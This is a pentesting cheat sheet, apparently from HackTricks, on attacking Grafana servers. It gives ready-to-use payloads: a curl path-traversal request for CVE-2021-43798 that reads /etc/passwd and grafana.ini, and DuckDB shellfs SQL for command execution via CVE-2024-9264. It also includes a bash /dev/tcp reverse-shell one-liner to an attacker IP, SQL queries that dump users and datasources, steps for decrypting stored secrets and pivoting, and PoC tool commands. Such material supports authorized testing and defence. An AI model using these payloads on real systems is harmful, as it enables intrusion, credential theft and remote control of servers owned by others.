# Grafana — Recon, Path Traversal & SQL-Expressions RCE

`network-services-pentesting/pentesting-web/grafana.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/grafana.md)

> Grafana offers pre-auth plugin static-path traversal (CVE-2021-43798) for arbitrary file read, post-auth DuckDB SQL-Expressions RCE (CVE-2024-9264), and rich secret/datasource looting once secret_key + grafana.db are obtained.

## Fire when you see (fingerprints)
- Grafana login page / branding; /api/health returning JSON {commit,database,version}
- window.grafanaBootData object in frontend JS (datasource jsonData, settings)
- /public/plugins/<plugin-id>/ static asset paths
- Surrogate/cookie 'grafana_session'; /swagger-ui and /api/admin/settings
- built-in plugin ids: alertlist, annolist, barchart, dashlist, prometheus, mysql, postgres, loki, text
- config at /etc/grafana/grafana.ini, db at /var/lib/grafana/grafana.db


## Detection
- GET /api/health -> map exact build (commit/version) to advisories
- GET /api/plugins | jq '.[].id' to enumerate plugins
- Inspect window.grafanaBootData from DevTools with a Viewer or anonymous session for datasource jsonData recon
- Check /api/admin/settings (Swagger) for expressions.enabled=true and version
- which duckdb on host confirms CVE-2024-9264 exploit precondition


## Exploitation
- CVE-2021-43798 pre-auth path traversal: curl --path-as-is 'http://host/public/plugins/alertlist/../../../../../../../../etc/passwd' (and .../etc/grafana/grafana.ini)
- Read grafana.ini -> recover secret_key, admin_user/password, SMTP/OAuth/renderer creds; read grafana.db
- CVE-2024-9264 SQL Expressions RCE (Viewer+): INSTALL shellfs FROM community; LOAD shellfs; SELECT * FROM read_csv('CMD >/tmp/out 2>&1 |'); then SELECT content FROM read_blob('/tmp/out')
- DuckDB file functions for LFI instead of command exec
- In-platform (role-dependent): invite users, generate API keys/service-account tokens, install malicious plugins


## Escalation
- secret_key + grafana.db = decrypt envelope-encrypted secrets (v9+ DEK/KEK); replay DB in attacker Grafana using same secret_key
- SQL Expressions RCE -> reverse shell: CMD = bash -c 'bash -i >& /dev/tcp/IP/443 0>&1' with nc -lnvp 443; uid=0 if container runs as root
- Plugin abuse: Infinity plugin <3.4.1 SSRF; Image Renderer plugin turns other bugs into full-read SSRF
- jsonData recon -> internal hosts/tenants/Prometheus-Loki URLs/AWS regions -> pivot internal
- 2025 client-side traversal + open-redirect chain against plugin assets / dashboard script loaders / token-rotation redirects


## Bypasses
- A reverse proxy that normalizes traversal segments can mask CVE-2021-43798 — test with --path-as-is and unnormalized paths
- Built-in plugin ids avoid needing plugin enumeration first for the traversal


## Payloads
```
curl -s --path-as-is "http://grafana.target/public/plugins/alertlist/../../../../../../../../etc/grafana/grafana.ini"
SELECT 1; INSTALL shellfs FROM community; LOAD shellfs; SELECT * FROM read_csv('id >/tmp/grafana_cmd_output 2>&1 |');
SELECT content FROM read_blob('/tmp/grafana_cmd_output');
SQLite: SELECT id,org_id,name,type,url,access,is_default,json_data FROM data_source; SELECT id,org_id,uid,login,email,is_admin FROM user;
```


## Tools
- nollium/CVE-2024-9264 PoC (python3 CVE-2024-9264.py -u USER -p PASS -c id http://target)
- cfreal/ten framework
- nuclei template CVE-2021-43798
- curl --path-as-is, jq, sqlite3


## Notes
- jsonData is browser-readable (recon gold); secureJsonData is encrypted server-side and not readable from browser after save
- CVE-2021-43798 affects 8.0.0-beta1 to 8.3.0
- Do not assume uid=0 is default — confirm per container


## Related
- file-inclusion/ (server-side path traversal)
- client-side-path-traversal.md
- open-redirect.md
- CVE-2021-43798
- CVE-2024-9264

